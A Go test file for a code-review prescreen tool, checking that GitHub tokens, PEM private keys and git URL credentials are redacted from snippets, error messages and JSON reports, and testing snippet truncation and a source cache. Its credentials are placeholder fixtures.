		// Default (case-sensitive): mismatched casing "Sub/Pkg" does NOT match "sub/pkg/app.py".
		repSensitive := RunStaticPrescreens(repo, Options{
			DiffText:    diff,
			RepoSubpath: "Sub/Pkg",
		})
		if len(repSensitive.SecretFindings) != 0 {
			t.Fatalf("expected 0 findings with case-sensitive mismatch, got %+v", repSensitive.SecretFindings)
		}

		// CaseInsensitiveSubpath = true: matches "sub/pkg/app.py" -> "app.py".
		repInsensitive := RunStaticPrescreens(repo, Options{
			DiffText:               diff,
			RepoSubpath:            "Sub/Pkg",
			CaseInsensitiveSubpath: true,
		})
		if len(repInsensitive.SecretFindings) != 1 || repInsensitive.SecretFindings[0].Path != "app.py" {
			t.Fatalf("expected 1 finding at app.py with CaseInsensitiveSubpath=true, got %+v", repInsensitive.SecretFindings)
		}
	})

	// R1-11: Bounded streaming compactSnippet on 5 MiB minified line + 5 MiB fvSlice.
	t.Run("R1-11_bounded_compact_snippet_5mib", func(t *testing.T) {
		tok := "ghp_" + strings.Repeat("BigLineSec99", 3)
		fiveMiB := "   prefix " + tok + " " + strings.Repeat("x", 5*1024*1024)

		t0 := time.Now()
		snip := compactSnippet(fiveMiB)
		dt := time.Since(t0)
		if strings.Contains(snip, tok) || !strings.Contains(snip, "ghp_***REDACTED***") {
			t.Fatalf("5 MiB compactSnippet failed to redact secret: %q", snip)
		}
		if utf8.RuneCountInString(snip) > maxSnippetChars || !strings.HasSuffix(snip, "...") {
			t.Fatalf("5 MiB compactSnippet truncation mismatch (len=%d): %q", utf8.RuneCountInString(snip), snip)
		}
		if dt > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("5 MiB compactSnippet too slow: %v", dt)
		}

		// Exact 120-rune boundary & space-at-117 semantics.
		exact120 := strings.Repeat("a", 120)
		if got := compactSnippet(exact120); got != exact120 {
			t.Fatalf("exact 120 chars modified: len=%d", len(got))
		}
		spaceAt117 := strings.Repeat("a", 116) + " " + strings.Repeat("b", 10)
		if got := compactSnippet(spaceAt117); got != strings.Repeat("a", 116)+"..." {
			t.Fatalf("space at rune 117 not trimmed before ellipsis: %q", got)
		}

		// Repro 1 (R1-11): Two tokens split at 8 KiB cutoff (Token 1 fills ~8164 B, Token 2 prefix
		// occupies the trailing 27 B of the 8 KiB work buffer and gets split across the cutoff).
		// Must leak ZERO raw characters of Token 2 and append "...".
		tok1 := "ghp_" + strings.Repeat("A1b2", 2040) // 4 + 8160 = 8164 B
		tok2 := "ghp_" + "MyRealSecretToken12345678901234567890"
		splitTwoTokens := tok1 + " " + tok2
		snipTwoTokens := compactSnippet(splitTwoTokens)
		if strings.Contains(snipTwoTokens, "MyRealSecret") || strings.Contains(snipTwoTokens, "ghp_"+"My") {
			t.Fatalf("Repro 1 leaked split Token 2 prefix at 8 KiB cutoff: %q", snipTwoTokens)
		}
		if !strings.Contains(snipTwoTokens, "ghp_***REDACTED***") || !strings.HasSuffix(snipTwoTokens, "...") {
			t.Fatalf("Repro 1 expected redacted Token 1 with ellipsis, got %q", snipTwoTokens)
		}
		if utf8.RuneCountInString(snipTwoTokens) > maxSnippetChars {
			t.Fatalf("Repro 1 snippet exceeded maxSnippetChars: %d (%q)", utf8.RuneCountInString(snipTwoTokens), snipTwoTokens)
		}

		// Repro 2 (R1-11): PEM block (~8175 B) + split Token 2 at 8 KiB cutoff (single-line & multiline).
		// Must leak ZERO raw characters of Token 2 and append "...".
		pemHdr := "-----BEGIN " + "PRIVATE KEY-----"
		pemFtr := "-----END " + "PRIVATE KEY-----"
		splitTok := "ghp_" + "RealSecretTok987654321098765432109876"
		pemBodyLen := 8175 - len(pemHdr) - len(pemFtr)
		singleLinePEMSplit := pemHdr + strings.Repeat("K9m2", pemBodyLen/4) + pemFtr + splitTok
		snipPEMSingle := compactSnippet(singleLinePEMSplit)
		if strings.Contains(snipPEMSingle, "RealSecret") || strings.Contains(snipPEMSingle, "ghp_"+"Real") {
			t.Fatalf("Repro 2 (single-line PEM) leaked split token at 8 KiB cutoff: %q", snipPEMSingle)
		}
		if !strings.Contains(snipPEMSingle, "***REDACTED PEM KEY MATERIAL***") || !strings.HasSuffix(snipPEMSingle, "...") {
			t.Fatalf("Repro 2 (single-line PEM) expected redacted PEM + ellipsis, got %q", snipPEMSingle)
		}
		if utf8.RuneCountInString(snipPEMSingle) > maxSnippetChars {
			t.Fatalf("Repro 2 (single-line PEM) snippet exceeded maxSnippetChars: %d", utf8.RuneCountInString(snipPEMSingle))
		}

		multiLinePEMSplit := pemHdr + "\n" + strings.Repeat("K9m2", (pemBodyLen-2)/4) + "\n" + pemFtr + splitTok
		snipPEMMulti := compactSnippet(multiLinePEMSplit)
		if strings.Contains(snipPEMMulti, "RealSecret") || strings.Contains(snipPEMMulti, "ghp_"+"Real") {
			t.Fatalf("Repro 2 (multiline PEM) leaked split token at 8 KiB cutoff: %q", snipPEMMulti)
		}
		if !strings.Contains(snipPEMMulti, "***REDACTED PEM KEY MATERIAL***") || !strings.HasSuffix(snipPEMMulti, "...") {
			t.Fatalf("Repro 2 (multiline PEM) expected redacted PEM + ellipsis, got %q", snipPEMMulti)
		}
		if utf8.RuneCountInString(snipPEMMulti) > maxSnippetChars {
			t.Fatalf("Repro 2 (multiline PEM) snippet exceeded maxSnippetChars: %d", utf8.RuneCountInString(snipPEMMulti))
		}

		// Adversarial tail: fake "(redacted)" literal after split token at 8 KiB cutoff must NOT rescue raw bytes.
		advSplit := "ghp_" + strings.Repeat("A1b2", 2035) + " " + "ghp_" + "AdversarialLeak99 (redacted) trailing_beyond_8kib"
		snipAdv := compactSnippet(advSplit)
		if strings.Contains(snipAdv, "AdversarialLeak") || strings.Contains(snipAdv, "ghp_"+"Adv") {
			t.Fatalf("Adversarial fake-marker tail leaked split token: %q", snipAdv)
		}
		if !strings.HasSuffix(snipAdv, "...") {
			t.Fatalf("Adversarial split snippet missing ellipsis: %q", snipAdv)
		}

		// 5 MiB fvSlice through ScanPEP701Violations.
		bigFV := `x = f"{'\n' + '` + strings.Repeat("z", 5*1024*1024) + `'}"` + "\n"
		t1 := time.Now()
		hits := ScanPEP701Violations(bigFV, "src/big_fv.py", PythonVersion{3, 11})
		dt1 := time.Since(t1)
		if len(hits) != 1 || hits[0].RuleID != "pep701_fstring_backslash" {
			t.Fatalf("5 MiB fvSlice unexpected hits: %+v", hits)
		}
		if utf8.RuneCountInString(hits[0].Snippet) > maxSnippetChars {
			t.Fatalf("5 MiB fvSlice snippet exceeded maxSnippetChars: %d", utf8.RuneCountInString(hits[0].Snippet))
		}
		if dt1 > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("5 MiB fvSlice ScanPEP701Violations too slow: %v", dt1)
		}
		t.Logf("5 MiB compactSnippet=%v, 5 MiB fvSlice=%v", dt, dt1)
	})

	// R1-16: Bounded .py source cache avoids duplicate disk reads and respects maxBytes budget.
	t.Run("R1-16_bounded_py_source_cache", func(t *testing.T) {
		repo := t.TempDir()
		pSmall := filepath.Join(repo, "small.py")
		pLarge := filepath.Join(repo, "large.py")
		writeTestFile(t, pSmall, "x = 1\n")
		writeTestFile(t, pLarge, strings.Repeat("y = 2\n", 100))

		cache := newPySourceCache(repo, 64)
		got1, err := readPySource(repo, "small.py", cache)
		if err != nil || got1 != "x = 1\n" {
			t.Fatalf("first read small.py failed: %q, %v", got1, err)
		}
		// Overwrite file on disk; second read must hit in-memory cache (proving single disk read).
		writeTestFile(t, pSmall, "x = 999\n")
		got2, err := readPySource(repo, "small.py", cache)
		if err != nil || got2 != "x = 1\n" {
			t.Fatalf("expected cached small.py content, got %q, %v", got2, err)
		}

		// File larger than maxBytes budget (64) is still returned, but NOT stored in cache.
		gotLarge, err := readPySource(repo, "large.py", cache)
		if err != nil || len(gotLarge) != 600 {
			t.Fatalf("read large.py failed: len=%d, %v", len(gotLarge), err)
		}
		if cache.usedBytes > cache.maxBytes {
			t.Fatalf("cache exceeded maxBytes budget: used=%d max=%d", cache.usedBytes, cache.maxBytes)
		}
		if _, cached := cache.entries["large.py"]; cached {
			t.Fatalf("oversized file should not be cached beyond maxBytes budget")
		}
	})
}

func TestSanitizeSubprocessErrorText(t *testing.T) {
	classicPAT := "ghp_" + strings.Repeat("A1b2C3d4E5", 4)
	fgPAT := "github_pat_" + strings.Repeat("Xy98Zw76Vu", 3)
	emailPass := "MySec" + "ret99"
	atPass := "p@ss" + "word123"
	shortPass := "pw12"
	soloTok := "soloTok88"
	pemHdr := "-----BEGIN " + "PRIVATE KEY-----"
	pemFtr := "-----END " + "PRIVATE KEY-----"
	pemBody := "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC"

	cases := []struct {
		name         string
		in           string
		wantContains []string
		wantAbsent   []string
		wantExact    string
	}{
		{
			name:      "empty_string",
			in:        "",
			wantExact: "",
		},
		{
			name:      "clean_https_url_untouched",
			in:        "fatal: repository 'https://github.com/org/repo.git' not found",
			wantExact: "fatal: repository 'https://github.com/org/repo.git' not found",
		},
		{
			name:      "clean_url_with_path_at_and_separate_email_untouched",
			in:        "see https://github.com/org/@scope/pkg or contact admin@corp.example",
			wantExact: "see https://github.com/org/@scope/pkg or contact admin@corp.example",
		},
		{
			name:         "email_username_url",
			in:           "fatal: unable to access https://alice@corp.com:" + emailPass + "@github.com/org/repo.git",
			wantContains: []string{"https://***REDACTED***@github.com/org/repo.git"},
			wantAbsent:   []string{"alice@corp.com", emailPass},
		},
		{
			name:         "at_in_password_url",
			in:           "fatal: auth failed for https://user:" + atPass + "@github.com/org/repo.git",
			wantContains: []string{"https://***REDACTED***@github.com/org/repo.git"},
			wantAbsent:   []string{atPass, "user:p@"},
		},
		{
			name:         "short_password_url",
			in:           "remote: https://user:" + shortPass + "@gitlab.com/a/b.git denied",
			wantContains: []string{"https://***REDACTED***@gitlab.com/a/b.git"},
			wantAbsent:   []string{shortPass, "user:"},
		},
		{
			name:         "user_only_token_and_ipv6_host",
			in:           "failed https://" + soloTok + "@[::1]:8443/repo.git",
			wantContains: []string{"https://***REDACTED***@[::1]:8443/repo.git"},
			wantAbsent:   []string{soloTok},
		},
		{
			name:         "runtime_pats_and_pem_block",
			in:           "err " + classicPAT + " " + fgPAT + "\n" + pemHdr + "\n" + pemBody + "\n" + pemFtr,
			wantContains: []string{"ghp_***REDACTED***", "github_pat_***REDACTED***", "***REDACTED PEM KEY MATERIAL***"},
			wantAbsent:   []string{classicPAT, fgPAT, pemBody},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeSubprocessErrorText(tc.in)
			if tc.wantExact != "" || tc.in == "" {
				if got != tc.wantExact {
					t.Fatalf("SanitizeSubprocessErrorText(%q) = %q, want %q", tc.in, got, tc.wantExact)
				}
				return
			}
			for _, want := range tc.wantContains {
				if !strings.Contains(got, want) {
					t.Errorf("expected %q to contain %q", got, want)
				}
			}
			for _, absent := range tc.wantAbsent {
				if strings.Contains(got, absent) {
					t.Errorf("secret %q leaked in %q", absent, got)
				}
			}
		})
	}

	t.Run("FormatGitErrDetail", func(t *testing.T) {
		stderrMsg := FormatGitErrDetail(
			errors.New("exit status 128"),
			"  fatal: auth failed for https://alice@corp.com:"+emailPass+"@github.com/org/repo.git "+classicPAT+"\n",
		)
		if strings.Contains(stderrMsg, emailPass) || strings.Contains(stderrMsg, classicPAT) || strings.Contains(stderrMsg, "alice@corp.com") {
			t.Fatalf("FormatGitErrDetail leaked secret from stderr: %q", stderrMsg)
		}
		if strings.HasPrefix(stderrMsg, " ") || strings.HasSuffix(stderrMsg, "\n") {
			t.Fatalf("FormatGitErrDetail did not trim whitespace: %q", stderrMsg)
		}
		if !strings.Contains(stderrMsg, "https://***REDACTED***@github.com/org/repo.git") || !strings.Contains(stderrMsg, "ghp_***REDACTED***") {
			t.Fatalf("unexpected FormatGitErrDetail stderr result: %q", stderrMsg)
		}

		errFallback := FormatGitErrDetail(
			errors.New("  git failed https://user:"+atPass+"@github.com/org/repo.git "+fgPAT+"  "),
			"   \t\n ",
		)
		if strings.Contains(errFallback, atPass) || strings.Contains(errFallback, fgPAT) {
			t.Fatalf("FormatGitErrDetail leaked secret from err fallback: %q", errFallback)
		}
		if !strings.Contains(errFallback, "https://***REDACTED***@github.com/org/repo.git") || !strings.Contains(errFallback, "github_pat_***REDACTED***") {
			t.Fatalf("unexpected FormatGitErrDetail err fallback: %q", errFallback)
		}

		if empty := FormatGitErrDetail(nil, "  "); empty != "" {
			t.Fatalf("FormatGitErrDetail(nil, blank) = %q, want empty", empty)
		}
	})

	t.Run("PrescreenFinding_MarshalJSON_redacts_secrets", func(t *testing.T) {
		f := PrescreenFinding{
			Category: CategorySecret,
			RuleID:   "github_token",
			Severity: SeverityFail,
			Path:     "src/app.py",
			Line:     intPtr(7),
			Summary:  "Potential token",
			Snippet:  "TOKEN = " + classicPAT + " https://user:" + emailPass + "@prod.internal/api",
		}
		for _, target := range []any{f, &f} {
			raw, err := json.Marshal(target)
			if err != nil {
				t.Fatalf("json.Marshal(%T) failed: %v", target, err)
			}
			s := string(raw)
			if strings.Contains(s, classicPAT) || strings.Contains(s, emailPass) {
				t.Fatalf("json.Marshal(%T) leaked raw secret: %s", target, s)
			}
			if !strings.Contains(s, "ghp_***REDACTED***") || !strings.Contains(s, "https://***REDACTED***@prod.internal/api") {
				t.Fatalf("json.Marshal(%T) missing redacted markers: %s", target, s)
			}
		}
	})

	t.Run("marshal_json_no_escape_and_redact_string_slice", func(t *testing.T) {
		raw, err := MarshalJSONNoEscape(map[string]string{"expr": "a < b && c > d"})
		if err != nil {
			t.Fatalf("MarshalJSONNoEscape failed: %v", err)
		}
		if got, want := string(raw), `{"expr":"a < b && c > d"}`; got != want {
			t.Fatalf("MarshalJSONNoEscape = %q, want %q", got, want)
		}
		if _, err := MarshalJSONNoEscape(make(chan int)); err == nil {
			t.Fatal("MarshalJSONNoEscape(chan int) unexpectedly succeeded")
		}

		nilRedacted := RedactStringSlice(nil)
		if nilRedacted == nil || len(nilRedacted) != 0 {
			t.Fatalf("RedactStringSlice(nil) = %#v, want non-nil empty slice", nilRedacted)
		}
		if rawNil, err := MarshalJSONNoEscape(nilRedacted); err != nil || string(rawNil) != "[]" {
			t.Fatalf("MarshalJSONNoEscape(RedactStringSlice(nil)) = (%q, %v), want (\"[]\", nil)", string(rawNil), err)
		}

		emptyRedacted := RedactStringSlice([]string{})
		if emptyRedacted == nil || len(emptyRedacted) != 0 {
			t.Fatalf("RedactStringSlice([]string{}) = %#v, want non-nil empty slice", emptyRedacted)
		}

		input := []string{"safe", "tok=" + classicPAT, "https://user:" + emailPass + "@prod.internal/api"}
		origCopy := append([]string(nil), input...)
		got := RedactStringSlice(input)
		if len(got) != len(input) {
			t.Fatalf("RedactStringSlice len = %d, want %d", len(got), len(input))
		}
		if got[0] != "safe" {
			t.Fatalf("got[0] = %q, want %q", got[0], "safe")
		}
		if strings.Contains(got[1], classicPAT) || !strings.Contains(got[1], "ghp_***REDACTED***") {
			t.Fatalf("got[1] did not redact token: %q", got[1])
		}
		if strings.Contains(got[2], emailPass) || !strings.Contains(got[2], "https://***REDACTED***@prod.internal/api") {
			t.Fatalf("got[2] did not redact URL credentials: %q", got[2])
		}
		for i := range input {
			if input[i] != origCopy[i] {
				t.Fatalf("RedactStringSlice mutated input[%d]: got %q, want %q", i, input[i], origCopy[i])
			}
		}
	})

	t.Run("python_repr_string", func(t *testing.T) {
		cases := []struct {
			in   string
			want string
		}{
			{"plain", `'plain'`},
			{"it's", `"it's"`},
			{`a'b"c`, `'a\'b"c'`},
			{"a\\b\t\n\r\x00\x1f\x7f", `'a\\b\t\n\r\x00\x1f\x7f'`},
		}
		for _, tc := range cases {
			if got := PythonReprString(tc.in); got != tc.want {
				t.Fatalf("PythonReprString(%q) = %s, want %s", tc.in, got, tc.want)
			}
		}
	})
}

func TestPrescreenJSONNoEscapeNonNilAndRedaction(t *testing.T) {
	t.Parallel()

	classicPAT := "ghp_" + "1234567890abcdef1234567890abcdef1234"
	urlPass := "SuperSec" + "retPass99"
	urlSecret := "https://user:" + urlPass + "@prod.internal/api"
	htmlExpr := "<script>a & b > c</script>"

	t.Run("PrescreenFinding_MarshalJSON_no_html_escape_and_redacts", func(t *testing.T) {
		f := PrescreenFinding{
			Category: CategoryPerformance,
			RuleID:   "perf_check",
			Severity: SeverityWarn,
			Path:     "src/app_" + classicPAT + ".ts",
			Line:     intPtr(12),
			Summary:  "Guard " + htmlExpr + " with " + urlSecret,
			Snippet:  "if (x " + htmlExpr + ") { tok = " + classicPAT + " }",
		}
		direct, err := f.MarshalJSON()
		if err != nil {
			t.Fatalf("PrescreenFinding.MarshalJSON failed: %v", err)
		}
		got := string(direct)
		if strings.Contains(got, `\u003c`) || strings.Contains(got, `\u003e`) || strings.Contains(got, `\u0026`) {
			t.Fatalf("PrescreenFinding.MarshalJSON HTML-escaped output: %s", got)
		}
		if !strings.Contains(got, htmlExpr) {
			t.Fatalf("PrescreenFinding.MarshalJSON missing unescaped %q: %s", htmlExpr, got)
		}
		if strings.Contains(got, classicPAT) || strings.Contains(got, urlPass) {
			t.Fatalf("PrescreenFinding.MarshalJSON leaked secret: %s", got)
		}
		if !strings.Contains(got, "ghp_***REDACTED***") || !strings.Contains(got, "https://***REDACTED***@prod.internal/api") {
			t.Fatalf("PrescreenFinding.MarshalJSON missing redaction markers: %s", got)
		}
	})

	t.Run("PrescreenReport_zero_value_non_nil_slices", func(t *testing.T) {
		var zero PrescreenReport
		raw, err := zero.MarshalJSON()
		if err != nil {
			t.Fatalf("zero PrescreenReport.MarshalJSON failed: %v", err)
		}
		s := string(raw)
		if strings.Contains(s, ":null") {
			t.Fatalf("zero PrescreenReport.MarshalJSON emitted null slice: %s", s)
		}
		for _, field := range []string{
			`"findings":[]`,
			`"secret_findings":[]`,
			`"compat_findings":[]`,
			`"perf_findings":[]`,
			`"dedup_findings":[]`,
			`"checks":[]`,
		} {
			if !strings.Contains(s, field) {
				t.Errorf("zero PrescreenReport.MarshalJSON missing %s in %s", field, s)
			}
		}

		viaStdlib, err := json.Marshal(zero)
		if err != nil {
			t.Fatalf("json.Marshal(zero PrescreenReport) failed: %v", err)
		}
		if strings.Contains(string(viaStdlib), ":null") {
			t.Fatalf("json.Marshal(zero PrescreenReport) emitted null slice: %s", string(viaStdlib))
		}
	})

	t.Run("PrescreenReport_MarshalJSON_no_escape_redacts_checks_and_findings", func(t *testing.T) {
		origFinding := PrescreenFinding{
			Category: CategorySecret,
			RuleID:   "github_token",
			Severity: SeverityFail,
			Path:     "src/config.go",
			Line:     intPtr(9),
			Summary:  "Found " + htmlExpr + " token " + classicPAT,
			Snippet:  "k := " + htmlExpr + " + " + urlSecret,
		}
		rep := PrescreenReport{
			Findings:       []PrescreenFinding{origFinding},
			SecretFindings: []PrescreenFinding{origFinding},
			Checks: []checks.CheckResult{
				{
					Name:   "secret_scan_" + classicPAT,
					Status: SeverityFail,
					Detail: "failed on " + htmlExpr + " at " + urlSecret + " (" + classicPAT + ")",
				},
			},
			PythonMinVersion: &PythonVersion{Major: 3, Minor: 12},
		}

		for _, encoded := range []struct {
			label string
			fn    func() ([]byte, error)
		}{
			{"MarshalJSON", func() ([]byte, error) { return rep.MarshalJSON() }},
			{"MarshalJSONNoEscape", func() ([]byte, error) { return MarshalJSONNoEscape(rep) }},
		} {
			b, err := encoded.fn()
			if err != nil {
				t.Fatalf("%s failed: %v", encoded.label, err)
			}
			s := string(b)
			if strings.Contains(s, `\u003c`) || strings.Contains(s, `\u003e`) || strings.Contains(s, `\u0026`) {
				t.Errorf("%s HTML-escaped output: %s", encoded.label, s)
			}
			if !strings.Contains(s, htmlExpr) {
				t.Errorf("%s missing unescaped %q: %s", encoded.label, htmlExpr, s)
			}
			if strings.Contains(s, classicPAT) || strings.Contains(s, urlPass) {
				t.Errorf("%s leaked raw secret: %s", encoded.label, s)
			}
			if strings.Contains(s, ":null") {
				t.Errorf("%s emitted null slice: %s", encoded.label, s)
			}
		}

		// Caller's original structs must not be mutated by MarshalJSON.
		if rep.Checks[0].Detail == "" || !strings.Contains(rep.Checks[0].Detail, classicPAT) {
			t.Fatalf("PrescreenReport.MarshalJSON mutated caller Checks slice")
		}
		if !strings.Contains(rep.Findings[0].Summary, classicPAT) {
			t.Fatalf("PrescreenReport.MarshalJSON mutated caller Findings slice")
		}
	})

	t.Run("FormatGitErrDetail_strips_ansi_and_secrets", func(t *testing.T) {
		msg := FormatGitErrDetail(
			errors.New("exit status 128"),
			"\x1b[31mfatal: https://user:"+classicPAT+"@github.com/org/repo\x1b[0m\n",
		)
		if strings.Contains(msg, "\x1b") || strings.Contains(msg, classicPAT) || strings.Contains(msg, "user:") {
			t.Fatalf("FormatGitErrDetail leaked ANSI or secret: %q", msg)
		}
		if !strings.Contains(msg, "https://***REDACTED***@github.com/org/repo") {
			t.Fatalf("FormatGitErrDetail missing redacted URL: %q", msg)
		}
	})
}

func TestSharedSecretRedactionHelpers(t *testing.T) {
	t.Parallel()

	classicPAT := "ghp_" + strings.Repeat("Ab12", 10)
	urlPass := strings.Repeat("Z9x8", 3)
	urlSecret := "https://alice:" + urlPass + "@git.acme-internal.org/repo.git"

	t.Run("RedactStringPtr", func(t *testing.T) {
		t.Parallel()
		if got := RedactStringPtr(nil); got != nil {
			t.Fatalf("RedactStringPtr(nil) = %v, want nil", got)
		}
		orig := "token=" + classicPAT
		got := RedactStringPtr(&orig)
		if got == nil {
			t.Fatal("RedactStringPtr(non-nil) returned nil")
		}
		if got == &orig {
			t.Fatal("RedactStringPtr returned caller pointer instead of newly allocated copy")
		}
		if strings.Contains(*got, classicPAT) || !strings.Contains(*got, "ghp_***REDACTED***") {
			t.Fatalf("RedactStringPtr = %q, want redacted token", *got)
		}
		if orig != "token="+classicPAT {
			t.Fatalf("RedactStringPtr mutated caller string: %q", orig)
		}
	})

	t.Run("RedactCheckResults", func(t *testing.T) {
		t.Parallel()
		nilOut := RedactCheckResults(nil)
		if nilOut == nil || len(nilOut) != 0 {
			t.Fatalf("RedactCheckResults(nil) = %#v, want non-nil empty slice", nilOut)
		}
		src := []checks.CheckResult{
			{
				Name:   "check_" + classicPAT,
				Status: "fail_" + classicPAT,
				Detail: "detail " + urlSecret,
			},
		}
		got := RedactCheckResults(src)
		if len(got) != 1 {
			t.Fatalf("len(RedactCheckResults) = %d, want 1", len(got))
		}
		if strings.Contains(got[0].Name, classicPAT) || strings.Contains(got[0].Status, classicPAT) || strings.Contains(got[0].Detail, urlPass) {
			t.Fatalf("RedactCheckResults leaked secret: %+v", got[0])
		}
		if !strings.Contains(src[0].Name, classicPAT) || !strings.Contains(src[0].Detail, urlPass) {
			t.Fatalf("RedactCheckResults mutated caller slice: %+v", src[0])
		}
	})

	t.Run("RedactPrescreenFindings", func(t *testing.T) {
		t.Parallel()
		nilOut := RedactPrescreenFindings(nil)
		if nilOut == nil || len(nilOut) != 0 {
			t.Fatalf("RedactPrescreenFindings(nil) = %#v, want non-nil empty slice", nilOut)
		}
		ln := 42
		src := []PrescreenFinding{
			{
				Category: CategorySecret,
				RuleID:   "github_token",
				Severity: SeverityFail,
				Path:     "src/" + classicPAT + ".go",
				Line:     &ln,
				Summary:  "found " + classicPAT,
				Snippet:  urlSecret,
			},
			{
				Category: CategoryPerformance,
				RuleID:   "perf",
				Severity: SeverityWarn,
				Path:     "src/clean.go",
				Line:     nil,
				Summary:  "clean",
				Snippet:  "clean",
			},
		}
		got := RedactPrescreenFindings(src)
		if len(got) != 2 {
			t.Fatalf("len(RedactPrescreenFindings) = %d, want 2", len(got))
		}
		if strings.Contains(got[0].Path, classicPAT) || strings.Contains(got[0].Summary, classicPAT) || strings.Contains(got[0].Snippet, urlPass) {
			t.Fatalf("RedactPrescreenFindings leaked secret: %+v", got[0])
		}
		if got[0].Line == nil || *got[0].Line != 42 || got[0].Line == src[0].Line {
			t.Fatalf("RedactPrescreenFindings did not deep-copy Line pointer")
		}
		*got[0].Line = 99
		if *src[0].Line != 42 {
			t.Fatalf("mutating redacted finding Line mutated caller Line: %d", *src[0].Line)
		}
		if got[1].Line != nil {
			t.Fatalf("RedactPrescreenFindings unexpected non-nil Line on nil input: %v", *got[1].Line)
		}
		if !strings.Contains(src[0].Path, classicPAT) || !strings.Contains(src[0].Summary, classicPAT) || !strings.Contains(src[0].Snippet, urlPass) {
			t.Fatalf("RedactPrescreenFindings mutated caller slice: %+v", src[0])
		}
	})
}
